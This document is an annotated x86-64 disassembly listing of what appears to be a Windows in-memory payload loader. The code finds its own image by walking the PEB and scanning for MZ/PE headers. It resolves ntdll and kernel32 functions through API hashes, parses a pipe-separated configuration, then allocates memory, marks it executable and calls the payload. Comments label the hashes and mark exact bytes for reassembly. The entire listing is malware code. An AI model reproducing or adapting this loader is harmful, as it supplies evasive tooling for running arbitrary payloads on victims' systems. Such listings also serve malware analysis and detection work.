00002943: c7 44 24 20 7c 00 00 00    mov dword ptr [rsp + 0x20], 0x7c
0000294b: 4c 89 f1                   mov rcx, r14
0000294e: 49 89 46 68                mov qword ptr [r14 + 0x68], rax
00002952: e8 49 da ff ff             call 0x3a0
00002957: 49 89 c4                   mov r12, rax
0000295a: 48 85 c0                   test rax, rax
0000295d: 74 2c                      je 0x298b
0000295f: 4d 8d 46 70                lea r8, [r14 + 0x70]
00002963: 48 89 c2                   mov rdx, rax
00002966: 4c 89 f1                   mov rcx, r14
00002969: e8 c2 08 00 00             call 0x3230
0000296e: 4d 89 e0                   mov r8, r12
00002971: 31 d2                      xor edx, edx
00002973: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
0000297c: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002980: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002984: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
0000298b: 41 89 d9                   mov r9d, ebx
0000298e: 49 89 f0                   mov r8, rsi
00002991: 48 89 fa                   mov rdx, rdi
00002994: 4c 89 f1                   mov rcx, r14
00002997: c7 44 24 20 7c 00 00 00    mov dword ptr [rsp + 0x20], 0x7c
0000299f: e8 fc d9 ff ff             call 0x3a0
000029a4: 49 89 c7                   mov r15, rax
000029a7: 48 85 c0                   test rax, rax
000029aa: 74 0f                      je 0x29bb
000029ac: 4d 8d 46 78                lea r8, [r14 + 0x78]
000029b0: 48 89 c2                   mov rdx, rax
000029b3: 4c 89 f1                   mov rcx, r14
000029b6: e8 75 08 00 00             call 0x3230
000029bb: 41 89 d9                   mov r9d, ebx
000029be: 49 89 f0                   mov r8, rsi
000029c1: 48 89 fa                   mov rdx, rdi
000029c4: 4c 89 f1                   mov rcx, r14
000029c7: c7 44 24 20 7c 00 00 00    mov dword ptr [rsp + 0x20], 0x7c
000029cf: e8 cc d9 ff ff             call 0x3a0
000029d4: 48 89 44 24 60             mov qword ptr [rsp + 0x60], rax
000029d9: 48 85 c0                   test rax, rax
000029dc: 74 12                      je 0x29f0
000029de: 4d 8d 86 80 00 00 00       lea r8, [r14 + 0x80]
000029e5: 48 89 c2                   mov rdx, rax
000029e8: 4c 89 f1                   mov rcx, r14
000029eb: e8 40 08 00 00             call 0x3230
000029f0: 41 89 d9                   mov r9d, ebx
000029f3: 49 89 f0                   mov r8, rsi
000029f6: 48 89 fa                   mov rdx, rdi
000029f9: 4c 89 f1                   mov rcx, r14
000029fc: c7 44 24 20 7c 00 00 00    mov dword ptr [rsp + 0x20], 0x7c
00002a04: e8 97 d9 ff ff             call 0x3a0
00002a09: 49 89 c5                   mov r13, rax
00002a0c: 48 85 c0                   test rax, rax
00002a0f: 74 12                      je 0x2a23
00002a11: 4d 8d 86 88 00 00 00       lea r8, [r14 + 0x88]
00002a18: 48 89 c2                   mov rdx, rax
00002a1b: 4c 89 f1                   mov rcx, r14
00002a1e: e8 0d 08 00 00             call 0x3230
00002a23: 41 89 d9                   mov r9d, ebx
00002a26: 49 89 f0                   mov r8, rsi
00002a29: 48 89 fa                   mov rdx, rdi
00002a2c: 4c 89 f1                   mov rcx, r14
00002a2f: c7 44 24 20 7c 00 00 00    mov dword ptr [rsp + 0x20], 0x7c
00002a37: e8 64 d9 ff ff             call 0x3a0
00002a3c: 48 89 44 24 58             mov qword ptr [rsp + 0x58], rax
00002a41: 48 85 c0                   test rax, rax
00002a44: 74 12                      je 0x2a58
00002a46: 4d 8d 86 90 00 00 00       lea r8, [r14 + 0x90]
00002a4d: 48 89 c2                   mov rdx, rax
00002a50: 4c 89 f1                   mov rcx, r14
00002a53: e8 d8 07 00 00             call 0x3230
00002a58: 41 89 d9                   mov r9d, ebx
00002a5b: 49 89 f0                   mov r8, rsi
00002a5e: 48 89 fa                   mov rdx, rdi
00002a61: 4c 89 f1                   mov rcx, r14
00002a64: c7 44 24 20 7c 00 00 00    mov dword ptr [rsp + 0x20], 0x7c
00002a6c: e8 2f d9 ff ff             call 0x3a0
00002a71: 48 89 c1                   mov rcx, rax
00002a74: e8 77 07 00 00             call 0x31f0
00002a79: 41 89 d9                   mov r9d, ebx
00002a7c: 49 89 f0                   mov r8, rsi
00002a7f: 48 89 fa                   mov rdx, rdi
00002a82: c7 44 24 20 7c 00 00 00    mov dword ptr [rsp + 0x20], 0x7c
00002a8a: 4c 89 f1                   mov rcx, r14
00002a8d: 41 89 86 ac 00 00 00       mov dword ptr [r14 + 0xac], eax
00002a94: e8 07 d9 ff ff             call 0x3a0
00002a99: 48 89 c1                   mov rcx, rax
00002a9c: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
00002aa1: e8 4a 07 00 00             call 0x31f0
00002aa6: 41 89 d9                   mov r9d, ebx
00002aa9: 49 89 f0                   mov r8, rsi
00002aac: 48 89 fa                   mov rdx, rdi
00002aaf: c7 44 24 20 7c 00 00 00    mov dword ptr [rsp + 0x20], 0x7c
00002ab7: 4c 89 f1                   mov rcx, r14
00002aba: 41 89 86 a8 00 00 00       mov dword ptr [r14 + 0xa8], eax
00002ac1: e8 da d8 ff ff             call 0x3a0
00002ac6: 41 89 d9                   mov r9d, ebx
00002ac9: 49 89 f0                   mov r8, rsi
00002acc: 48 89 fa                   mov rdx, rdi
00002acf: c7 44 24 20 7c 00 00 00    mov dword ptr [rsp + 0x20], 0x7c
00002ad7: 4c 89 f1                   mov rcx, r14
00002ada: 49 89 06                   mov qword ptr [r14], rax
00002add: e8 be d8 ff ff             call 0x3a0
00002ae2: 48 89 c1                   mov rcx, rax
00002ae5: 48 89 44 24 48             mov qword ptr [rsp + 0x48], rax
00002aea: e8 01 07 00 00             call 0x31f0
00002aef: 41 89 d9                   mov r9d, ebx
00002af2: 49 89 f0                   mov r8, rsi
00002af5: 48 89 fa                   mov rdx, rdi
00002af8: c7 44 24 20 7c 00 00 00    mov dword ptr [rsp + 0x20], 0x7c
00002b00: 4c 89 f1                   mov rcx, r14
00002b03: 41 89 86 a4 00 00 00       mov dword ptr [r14 + 0xa4], eax
00002b0a: e8 91 d8 ff ff             call 0x3a0
00002b0f: 41 89 d9                   mov r9d, ebx
00002b12: 49 89 f0                   mov r8, rsi
00002b15: 48 89 fa                   mov rdx, rdi
00002b18: c7 44 24 20 7c 00 00 00    mov dword ptr [rsp + 0x20], 0x7c
00002b20: 4c 89 f1                   mov rcx, r14
00002b23: 49 89 86 b8 00 00 00       mov qword ptr [r14 + 0xb8], rax
00002b2a: e8 71 d8 ff ff             call 0x3a0
00002b2f: 41 89 d9                   mov r9d, ebx
00002b32: 49 89 f0                   mov r8, rsi
00002b35: 48 89 fa                   mov rdx, rdi
00002b38: c7 44 24 20 7c 00 00 00    mov dword ptr [rsp + 0x20], 0x7c
00002b40: 4c 89 f1                   mov rcx, r14
00002b43: 49 89 86 b0 00 00 00       mov qword ptr [r14 + 0xb0], rax
00002b4a: e8 51 d8 ff ff             call 0x3a0
00002b4f: 41 89 d9                   mov r9d, ebx
00002b52: 49 89 f0                   mov r8, rsi
00002b55: 48 89 fa                   mov rdx, rdi
00002b58: c7 44 24 20 7c 00 00 00    mov dword ptr [rsp + 0x20], 0x7c
00002b60: 4c 89 f1                   mov rcx, r14
00002b63: 49 89 86 98 00 00 00       mov qword ptr [r14 + 0x98], rax
00002b6a: e8 31 d8 ff ff             call 0x3a0
00002b6f: 49 89 46 08                mov qword ptr [r14 + 8], rax
00002b73: eb 55                      jmp 0x2bca
00002b75: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00002b78: 49 63 86 a0 00 00 00       movsxd rax, dword ptr [r14 + 0xa0]
00002b7f: 4c 89 e2                   mov rdx, r12
00002b82: 4c 89 f1                   mov rcx, r14
00002b85: 4d 8d 44 c6 10             lea r8, [r14 + rax*8 + 0x10]
00002b8a: e8 a1 06 00 00             call 0x3230
00002b8f: 31 d2                      xor edx, edx
00002b91: 4d 89 e0                   mov r8, r12
00002b94: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002b9d: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002ba1: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002ba5: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002bac: 49 63 96 a0 00 00 00       movsxd rdx, dword ptr [r14 + 0xa0]
00002bb3: 48 89 d0                   mov rax, rdx
00002bb6: 49 8b 54 d6 10             mov rdx, qword ptr [r14 + rdx*8 + 0x10]
00002bbb: 80 3a 7c                   cmp byte ptr [rdx], 0x7c
00002bbe: 74 48                      je 0x2c08
00002bc0: 83 c0 01                   add eax, 1
00002bc3: 41 89 86 a0 00 00 00       mov dword ptr [r14 + 0xa0], eax
00002bca: 41 89 d9                   mov r9d, ebx
00002bcd: 49 89 f0                   mov r8, rsi
00002bd0: 48 89 fa                   mov rdx, rdi
00002bd3: 4c 89 f1                   mov rcx, r14
00002bd6: c7 44 24 20 2c 00 00 00    mov dword ptr [rsp + 0x20], 0x2c
00002bde: e8 bd d7 ff ff             call 0x3a0
00002be3: 49 89 c4                   mov r12, rax
00002be6: 48 85 c0                   test rax, rax
00002be9: 75 8d                      jne 0x2b78
00002beb: 41 8b 86 a0 00 00 00       mov eax, dword ptr [r14 + 0xa0]
00002bf2: 83 e8 01                   sub eax, 1
00002bf5: 48 98                      cdqe
00002bf7: 49 8b 5c c6 10             mov rbx, qword ptr [r14 + rax*8 + 0x10]
00002bfc: 48 89 d9                   mov rcx, rbx
00002bff: e8 ac 0a 00 00             call 0x36b0
00002c04: c6 04 03 00                mov byte ptr [rbx + rax], 0
00002c08: 48 8b 44 24 68             mov rax, qword ptr [rsp + 0x68]
00002c0d: 4c 89 f1                   mov rcx, r14
00002c10: 49 89 86 c0 00 00 00       mov qword ptr [r14 + 0xc0], rax
00002c17: e8 64 ec ff ff             call 0x1880
00002c1c: 31 d2                      xor edx, edx
00002c1e: 4d 8b 46 60                mov r8, qword ptr [r14 + 0x60]
00002c22: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002c2b: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002c2f: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002c33: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002c3a: 31 d2                      xor edx, edx
00002c3c: 4d 8b 46 68                mov r8, qword ptr [r14 + 0x68]
00002c40: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002c49: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002c4d: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002c51: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002c58: 31 d2                      xor edx, edx
00002c5a: 4d 8b 46 70                mov r8, qword ptr [r14 + 0x70]
00002c5e: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002c67: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002c6b: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002c6f: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002c76: 31 d2                      xor edx, edx
00002c78: 4d 8b 46 78                mov r8, qword ptr [r14 + 0x78]
00002c7c: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002c85: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002c89: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002c8d: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002c94: 31 d2                      xor edx, edx
00002c96: 4d 8b 86 80 00 00 00       mov r8, qword ptr [r14 + 0x80]
00002c9d: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002ca6: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002caa: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002cae: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002cb5: 31 d2                      xor edx, edx
00002cb7: 4d 8b 86 88 00 00 00       mov r8, qword ptr [r14 + 0x88]
00002cbe: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002cc7: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002ccb: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002ccf: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002cd6: 31 d2                      xor edx, edx
00002cd8: 4d 8b 86 90 00 00 00       mov r8, qword ptr [r14 + 0x90]
00002cdf: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002ce8: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002cec: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002cf0: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002cf7: 31 d2                      xor edx, edx
00002cf9: 4c 8b 44 24 50             mov r8, qword ptr [rsp + 0x50]
00002cfe: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002d07: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002d0b: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002d0f: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002d16: 31 d2                      xor edx, edx
00002d18: 4d 8b 06                   mov r8, qword ptr [r14]
00002d1b: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002d24: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002d28: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002d2c: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002d33: 4c 8b 44 24 48             mov r8, qword ptr [rsp + 0x48]
00002d38: 31 d2                      xor edx, edx
00002d3a: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002d43: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002d47: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002d4b: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002d52: 4d 8b 86 b8 00 00 00       mov r8, qword ptr [r14 + 0xb8]
00002d59: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002d62: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002d66: 31 d2                      xor edx, edx
00002d68: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002d6c: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002d73: 4d 8b 86 b0 00 00 00       mov r8, qword ptr [r14 + 0xb0]
00002d7a: 31 d2                      xor edx, edx
00002d7c: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002d85: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002d89: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002d8d: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002d94: 4d 8b 86 98 00 00 00       mov r8, qword ptr [r14 + 0x98]
00002d9b: 31 d2                      xor edx, edx
00002d9d: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002da6: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002daa: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002dae: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002db5: 4d 8b 46 08                mov r8, qword ptr [r14 + 8]
00002db9: 31 d2                      xor edx, edx
00002dbb: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002dc4: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002dc8: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002dcc: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002dd3: 49 89 f0                   mov r8, rsi
00002dd6: 31 d2                      xor edx, edx
00002dd8: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002de1: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002de5: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002de9: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002df0: 4d 89 f8                   mov r8, r15
00002df3: 31 d2                      xor edx, edx
00002df5: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002dfe: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002e02: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002e06: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002e0d: 4c 8b 44 24 60             mov r8, qword ptr [rsp + 0x60]
00002e12: 31 d2                      xor edx, edx
00002e14: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002e1d: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002e21: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002e25: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002e2c: 4d 89 e8                   mov r8, r13
00002e2f: 31 d2                      xor edx, edx
00002e31: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002e3a: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002e3e: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002e42: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002e49: 4c 8b 44 24 58             mov r8, qword ptr [rsp + 0x58]
00002e4e: 31 d2                      xor edx, edx
00002e50: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002e59: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002e5d: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002e61: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002e68: 41 8b 86 a0 00 00 00       mov eax, dword ptr [r14 + 0xa0]
00002e6f: 85 c0                      test eax, eax
00002e71: 7e 31                      jle 0x2ea4
00002e73: 31 db                      xor ebx, ebx
00002e75: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00002e78: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002e81: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002e85: 4d 8b 44 de 10             mov r8, qword ptr [r14 + rbx*8 + 0x10]
00002e8a: 31 d2                      xor edx, edx
00002e8c: 48 83 c3 01                add rbx, 1
00002e90: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002e94: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002e9b: 41 39 9e a0 00 00 00       cmp dword ptr [r14 + 0xa0], ebx
00002ea2: 7f d4                      jg 0x2e78
00002ea4: c7 44 24 30 04 00 00 00    mov dword ptr [rsp + 0x30], 4
00002eac: 45 31 c9                   xor r9d, r9d
00002eaf: 4c 89 f1                   mov rcx, r14
00002eb2: 48 8d b4 24 88 00 00 00    lea rsi, [rsp + 0x88]
00002eba: c7 44 24 28 00 30 00 00    mov dword ptr [rsp + 0x28], 0x3000
00002ec2: 49 8b 86 d0 00 00 00       mov rax, qword ptr [r14 + 0xd0]
00002ec9: 48 8d 9c 24 90 00 00 00    lea rbx, [rsp + 0x90]
00002ed1: 48 c7 c2 ff ff ff ff       mov rdx, 0xffffffffffffffff
00002ed8: 48 89 74 24 20             mov qword ptr [rsp + 0x20], rsi
00002edd: 49 89 d8                   mov r8, rbx
00002ee0: 48 89 84 24 88 00 00 00    mov qword ptr [rsp + 0x88], rax
00002ee8: 48 c7 84 24 90 00 00 00 00 00 00 00 mov qword ptr [rsp + 0x90], 0
00002ef4: e8 17 0b 00 00             call 0x3a10
00002ef9: 85 c0                      test eax, eax
00002efb: 0f 88 99 00 00 00          js 0x2f9a
00002f01: 48 8b 8c 24 90 00 00 00    mov rcx, qword ptr [rsp + 0x90]
00002f09: 48 85 c9                   test rcx, rcx
00002f0c: 74 70                      je 0x2f7e
00002f0e: 49 8b 96 c8 00 00 00       mov rdx, qword ptr [r14 + 0xc8]
00002f15: 4d 8b 86 d0 00 00 00       mov r8, qword ptr [r14 + 0xd0]
00002f1c: e8 af 06 00 00             call 0x35d0
00002f21: 4d 8b 86 c8 00 00 00       mov r8, qword ptr [r14 + 0xc8]
00002f28: 31 d2                      xor edx, edx
00002f2a: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002f33: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002f37: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002f3b: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002f42: 49 89 f1                   mov r9, rsi
00002f45: 49 89 d8                   mov r8, rbx
00002f48: 4c 89 f1                   mov rcx, r14
00002f4b: 48 8d 84 24 84 00 00 00    lea rax, [rsp + 0x84]
00002f53: c7 44 24 20 20 00 00 00    mov dword ptr [rsp + 0x20], 0x20
00002f5b: 48 c7 c2 ff ff ff ff       mov rdx, 0xffffffffffffffff
00002f62: 48 89 44 24 28             mov qword ptr [rsp + 0x28], rax
00002f67: c7 84 24 84 00 00 00 00 00 00 00 mov dword ptr [rsp + 0x84], 0
00002f72: e8 99 0c 00 00             call 0x3c10
00002f77: ff 94 24 90 00 00 00       call qword ptr [rsp + 0x90]
00002f7e: 48 c7 c1 ff ff ff ff       mov rcx, 0xffffffffffffffff
00002f85: 45 31 c0                   xor r8d, r8d
00002f88: 31 d2                      xor edx, edx
; --- wait logic: WaitForSingleObject((HANDLE)-1, 0) [rcx=-1, edx=0, r8d=0] (non-blocking wait variant) ---
00002f8a: 41 ff 96 f0 00 00 00       call qword ptr [r14 + 0xf0]
00002f91: 31 c9                      xor ecx, ecx
00002f93: 41 ff 96 08 01 00 00       call qword ptr [r14 + 0x108]
00002f9a: 48 8d 65 c8                lea rsp, [rbp - 0x38]
00002f9e: 5b                         pop rbx
00002f9f: 5e                         pop rsi
00002fa0: 5f                         pop rdi
00002fa1: 41 5c                      pop r12
00002fa3: 41 5d                      pop r13
00002fa5: 41 5e                      pop r14
00002fa7: 41 5f                      pop r15
00002fa9: 5d                         pop rbp
00002faa: c3                         ret
00002fab: 90                         nop
00002fac: 90                         nop
00002fad: 90                         nop
00002fae: 90                         nop
00002faf: 90                         nop
00002fb0: 55                         push rbp
00002fb1: 31 c0                      xor eax, eax
00002fb3: 48 89 e5                   mov rbp, rsp
00002fb6: 41 55                      push r13
00002fb8: 49 89 cd                   mov r13, rcx
00002fbb: b9 45 00 00 00             mov ecx, 0x45
00002fc0: 41 54                      push r12
00002fc2: 57                         push rdi
00002fc3: 56                         push rsi
00002fc4: 53                         push rbx
00002fc5: 89 d3                      mov ebx, edx
00002fc7: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00002fcb: 48 81 ec a0 04 00 00       sub rsp, 0x4a0
00002fd2: 4c 8d a4 24 70 02 00 00    lea r12, [rsp + 0x270]
00002fda: 4c 89 e7                   mov rdi, r12
00002fdd: f3 48 ab                   rep stosq qword ptr [rdi], rax
00002fe0: 65 48 8b 14 25 60 00 00 00 mov rdx, qword ptr gs:[0x60]
00002fe9: 0f b6 82 bc 00 00 00       movzx eax, byte ptr [rdx + 0xbc]
00002ff0: 83 e0 70                   and eax, 0x70
00002ff3: 3c 70                      cmp al, 0x70
00002ff5: 0f 84 d9 01 00 00          je 0x31d4
00002ffb: 4c 8b 42 18                mov r8, qword ptr [rdx + 0x18]
00002fff: eb 0b                      jmp 0x300c
00003001: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00003008: 49 83 e8 01                sub r8, 1
0000300c: 66 41 81 38 4d 5a          cmp word ptr [r8], 0x5a4d   ; literal "MZ"
00003012: 75 f4                      jne 0x3008
00003014: 49 63 40 3c                movsxd rax, dword ptr [r8 + 0x3c]
00003018: 48 8d 50 c0                lea rdx, [rax - 0x40]
0000301c: 48 81 fa bf 03 00 00       cmp rdx, 0x3bf
00003023: 77 e3                      ja 0x3008
00003025: 41 81 3c 00 50 45 00 00    cmp dword ptr [r8 + rax], 0x4550
0000302d: 75 d9                      jne 0x3008
0000302f: ba cb 8e d3 7c             mov edx, 0x7cd38ecb   ; API hash 0x7cd38ecb -> RtlFreeHeap
00003034: 4c 89 e1                   mov rcx, r12
00003037: 48 8d 7c 24 30             lea rdi, [rsp + 0x30]
0000303c: 4c 89 e6                   mov rsi, r12
0000303f: 4c 89 84 24 48 03 00 00    mov qword ptr [rsp + 0x348], r8
00003047: e8 c4 d5 ff ff             call 0x610
0000304c: 4c 8b 84 24 48 03 00 00    mov r8, qword ptr [rsp + 0x348]
00003054: ba 3a c3 6e 5a             mov edx, 0x5a6ec33a   ; API hash 0x5a6ec33a -> sprintf
00003059: 4c 89 e1                   mov rcx, r12
0000305c: 48 89 84 24 90 03 00 00    mov qword ptr [rsp + 0x390], rax
00003064: e8 a7 d5 ff ff             call 0x610
00003069: 4c 8b 84 24 48 03 00 00    mov r8, qword ptr [rsp + 0x348]
00003071: ba 10 39 1f ce             mov edx, 0xce1f3910   ; API hash 0xce1f3910 -> NtProtectVirtualMemory
00003076: 4c 89 e1                   mov rcx, r12
00003079: 48 89 84 24 70 03 00 00    mov qword ptr [rsp + 0x370], rax
00003081: e8 8a d5 ff ff             call 0x610
00003086: 41 b8 01 00 00 00          mov r8d, 1
0000308c: 31 d2                      xor edx, edx
0000308e: 48 89 c1                   mov rcx, rax
00003091: 48 89 84 24 a0 03 00 00    mov qword ptr [rsp + 0x3a0], rax
00003099: e8 32 dd ff ff             call 0xdd0
0000309e: 48 8b 8c 24 a0 03 00 00    mov rcx, qword ptr [rsp + 0x3a0]
000030a6: 66 89 84 24 ea 03 00 00    mov word ptr [rsp + 0x3ea], ax
000030ae: e8 3d da ff ff             call 0xaf0
000030b3: 4c 8b 84 24 48 03 00 00    mov r8, qword ptr [rsp + 0x348]
000030bb: ba 4c 6c 1b 45             mov edx, 0x451b6c4c   ; API hash 0x451b6c4c -> LdrGetDllHandleEx
000030c0: 4c 89 e1                   mov rcx, r12
000030c3: 48 89 84 24 00 04 00 00    mov qword ptr [rsp + 0x400], rax
000030cb: e8 40 d5 ff ff             call 0x610
000030d0: 4c 8b 84 24 48 03 00 00    mov r8, qword ptr [rsp + 0x348]
000030d8: ba 25 f8 e6 12             mov edx, 0x12e6f825   ; API hash 0x12e6f825 -> LdrGetProcedureAddress
000030dd: 4c 89 e1                   mov rcx, r12
000030e0: 48 89 84 24 b0 03 00 00    mov qword ptr [rsp + 0x3b0], rax
000030e8: e8 23 d5 ff ff             call 0x610
000030ed: 41 b8 01 00 00 00          mov r8d, 1
000030f3: ba 5a 3d 6e fe             mov edx, 0xfe6e3d5a   ; module-name hash 0xfe6e3d5a -> kernel32.dll
000030f8: 31 c9                      xor ecx, ecx
000030fa: 48 89 84 24 a8 03 00 00    mov qword ptr [rsp + 0x3a8], rax
00003102: 48 c7 84 24 60 02 00 00 00 00 00 00 mov qword ptr [rsp + 0x260], 0
0000310e: 48 c7 84 24 68 02 00 00 00 00 00 00 mov qword ptr [rsp + 0x268], 0
0000311a: e8 b1 d6 ff ff             call 0x7d0
0000311f: 48 89 c1                   mov rcx, rax
00003122: 48 89 84 24 68 02 00 00    mov qword ptr [rsp + 0x268], rax
0000312a: e8 31 06 00 00             call 0x3760
0000312f: 45 31 c0                   xor r8d, r8d
00003132: 31 d2                      xor edx, edx
00003134: b9 01 00 00 00             mov ecx, 1
00003139: 01 c0                      add eax, eax
0000313b: 4c 8d 8c 24 60 02 00 00    lea r9, [rsp + 0x260]
00003143: 66 89 84 24 60 02 00 00    mov word ptr [rsp + 0x260], ax
0000314b: 83 c0 02                   add eax, 2
0000314e: 66 89 84 24 62 02 00 00    mov word ptr [rsp + 0x262], ax
00003156: 48 8d 84 24 50 03 00 00    lea rax, [rsp + 0x350]
0000315e: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
00003163: ff 94 24 b0 03 00 00       call qword ptr [rsp + 0x3b0]
0000316a: ba 52 09 2a 6e             mov edx, 0x6e2a0952   ; API hash 0x6e2a0952 -> NtFlushInstructionCache
0000316f: 4c 89 e1                   mov rcx, r12
00003172: 4c 8b 84 24 48 03 00 00    mov r8, qword ptr [rsp + 0x348]
0000317a: e8 91 d4 ff ff             call 0x610
0000317f: 41 b8 01 00 00 00          mov r8d, 1
00003185: 31 d2                      xor edx, edx
00003187: 48 89 c1                   mov rcx, rax
0000318a: 48 89 84 24 c8 03 00 00    mov qword ptr [rsp + 0x3c8], rax
00003192: e8 39 dc ff ff             call 0xdd0
00003197: 48 8b 8c 24 c8 03 00 00    mov rcx, qword ptr [rsp + 0x3c8]
0000319f: 66 89 84 24 f0 03 00 00    mov word ptr [rsp + 0x3f0], ax
000031a7: e8 44 d9 ff ff             call 0xaf0
000031ac: 4c 89 e1                   mov rcx, r12
000031af: 48 89 84 24 18 04 00 00    mov qword ptr [rsp + 0x418], rax
000031b7: e8 24 06 00 00             call 0x37e0
000031bc: b9 45 00 00 00             mov ecx, 0x45
000031c1: 41 89 d8                   mov r8d, ebx
000031c4: 4c 89 ea                   mov rdx, r13
000031c7: f3 48 a5                   rep movsq qword ptr [rdi], qword ptr [rsi]
000031ca: 48 8d 4c 24 30             lea rcx, [rsp + 0x30]
000031cf: e8 8c f3 ff ff             call 0x2560
000031d4: 48 8d 65 d8                lea rsp, [rbp - 0x28]
000031d8: 5b                         pop rbx
000031d9: 5e                         pop rsi
000031da: 5f                         pop rdi
000031db: 41 5c                      pop r12
000031dd: 41 5d                      pop r13
000031df: 5d                         pop rbp
000031e0: c3                         ret
